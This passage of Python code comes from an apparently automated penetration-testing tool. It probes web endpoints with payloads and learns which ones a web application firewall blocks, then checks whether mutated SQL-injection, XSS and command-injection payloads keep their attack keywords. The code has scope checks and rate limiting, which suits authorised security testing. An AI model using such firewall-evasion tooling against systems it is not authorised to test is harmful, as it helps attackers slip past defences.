        accuracy = _logistic_regression_accuracy(X, y, weights, bias)

        return DecisionBoundary(
            weights=weights,
            bias=bias,
            accuracy=accuracy,
            n_probes=len(probes),
            feature_names=FEATURE_NAMES,
            trained_at=time.time(),
        )

    async def _send_probe(
        self,
        endpoint: str,
        payload: str,
        param_name: str,
    ) -> Optional[ProbeResult]:
        """Send a single probe and classify the response."""
        if not self._http:
            # Dry run — simulate based on simple heuristics
            return self._simulate_probe(payload)

        try:
            # Rate limiting
            import asyncio
            await asyncio.sleep(self._min_interval)

            # Send as GET parameter
            url = endpoint
            params = {param_name: payload}
            start = time.monotonic()

            response = await self._http.get(url, params=params, timeout=10.0)
            elapsed_ms = (time.monotonic() - start) * 1000

            # Classify response
            blocked = self._classify_response(response.status_code, response.text)
            features = featurize_payload(payload)

            return ProbeResult(
                payload=payload,
                features=features,
                blocked=blocked,
                status_code=response.status_code,
                response_time_ms=elapsed_ms,
                response_snippet=response.text[:200],
            )

        except Exception as exc:
            logger.debug("Probe failed: %s", exc)
            return None

    def _simulate_probe(self, payload: str) -> ProbeResult:
        """Simulate WAF response for dry-run / testing.

        Uses a simple heuristic model: block if payload contains
        obvious attack patterns without encoding.
        """
        features = featurize_payload(payload)

        # Simple heuristic: block if too many raw keywords + low encoding
        sql_score = sum(features[:len(SQL_KEYWORDS)])
        xss_score = sum(features[len(SQL_KEYWORDS):len(SQL_KEYWORDS) + len(XSS_KEYWORDS)])
        encoding_score = features[FEATURE_NAMES.index("url_encoding_ratio")]
        entropy_score = features[FEATURE_NAMES.index("entropy")]

        # Higher keyword density + lower encoding = more likely blocked
        block_score = (sql_score + xss_score) * 2 - encoding_score - entropy_score * 0.5
        blocked = block_score > 0.3 + random.gauss(0, 0.1)

        return ProbeResult(
            payload=payload,
            features=features,
            blocked=blocked,
            status_code=403 if blocked else 200,
        )

    def _classify_response(self, status_code: int, body: str) -> bool:
        """Classify HTTP response as blocked or allowed."""
        # Status code based
        if status_code in (403, 406, 429, 503):
            return True
        if status_code == 200:
            # Check for soft blocks (WAF pages that return 200)
            body_lower = body.lower()
            block_indicators = [
                "access denied",
                "forbidden",
                "blocked",
                "waf",
                "firewall",
                "security",
                "cloudflare",
                "captcha",
                "challenge",
                "attention required",
                "ray id",
                "akamai",
                "incapsula",
                "sucuri",
                "mod_security",
                "not acceptable",
            ]
            for indicator in block_indicators:
                if indicator in body_lower:
                    return True
        return False

    def _is_in_scope(self, domain: str) -> bool:
        """Check if domain is in authorized scope."""
        if not self._scope_domains:
            return True
        return any(
            domain == d or domain.endswith("." + d)
            for d in self._scope_domains
        )

    def _cache_to_redis(
        self,
        domain: str,
        probes: List[ProbeResult],
        boundary: DecisionBoundary,
    ) -> None:
        """Cache probes and boundary to Redis for cross-agent sharing."""
        if not self._redis:
            return
        try:
            key_probes = f"waf_ml:{self._run_id}:{domain}:probes"
            key_boundary = f"waf_ml:{self._run_id}:{domain}:boundary"

            # Store last 1000 probes (compact form)
            probe_data = [
                {
                    "payload": p.payload[:500],
                    "blocked": p.blocked,
                    "features": p.features,
                }
                for p in probes[-1000:]
            ]
            self._redis.set(key_probes, json.dumps(probe_data), ex=_REDIS_TTL_S)
            self._redis.set(key_boundary, json.dumps(boundary.to_dict()), ex=_REDIS_TTL_S)

        except Exception as exc:
            logger.debug("Redis cache write failed: %s", exc)

    def load_from_redis(self, domain: str) -> Optional[DecisionBoundary]:
        """Load cached boundary from Redis (cross-agent sharing)."""
        if not self._redis:
            return None
        try:
            key = f"waf_ml:{self._run_id}:{domain}:boundary"
            raw = self._redis.get(key)
            if raw:
                boundary = DecisionBoundary.from_dict(json.loads(raw))
                self._boundaries[domain] = boundary
                logger.info(
                    "[WAFBoundaryMapper] Loaded boundary from Redis for %s "
                    "(accuracy=%.3f, probes=%d)",
                    domain, boundary.accuracy, boundary.n_probes,
                )
                return boundary
        except Exception as exc:
            logger.debug("Redis boundary load failed: %s", exc)
        return None


def _has_exploit_semantics(payload: str, vuln_type: str) -> bool:
    """Check if a mutated payload still carries exploit semantics."""
    decoded = payload
    for _ in range(5):
        try:
            new = urllib.parse.unquote(decoded)
            if new == decoded:
                break
            decoded = new
        except Exception:
            break

    decoded_lower = decoded.lower()
    if vuln_type == "sqli":
        return any(kw.lower() in decoded_lower for kw in ["select", "union", "or", "and", "sleep"])
    elif vuln_type == "xss":
        return any(kw in decoded_lower for kw in ["script", "alert", "onerror", "onload", "eval"])
    elif vuln_type == "cmdi":
        return any(kw in decoded_lower for kw in [";", "|", "`", "$(", "exec", "system"])
    return True
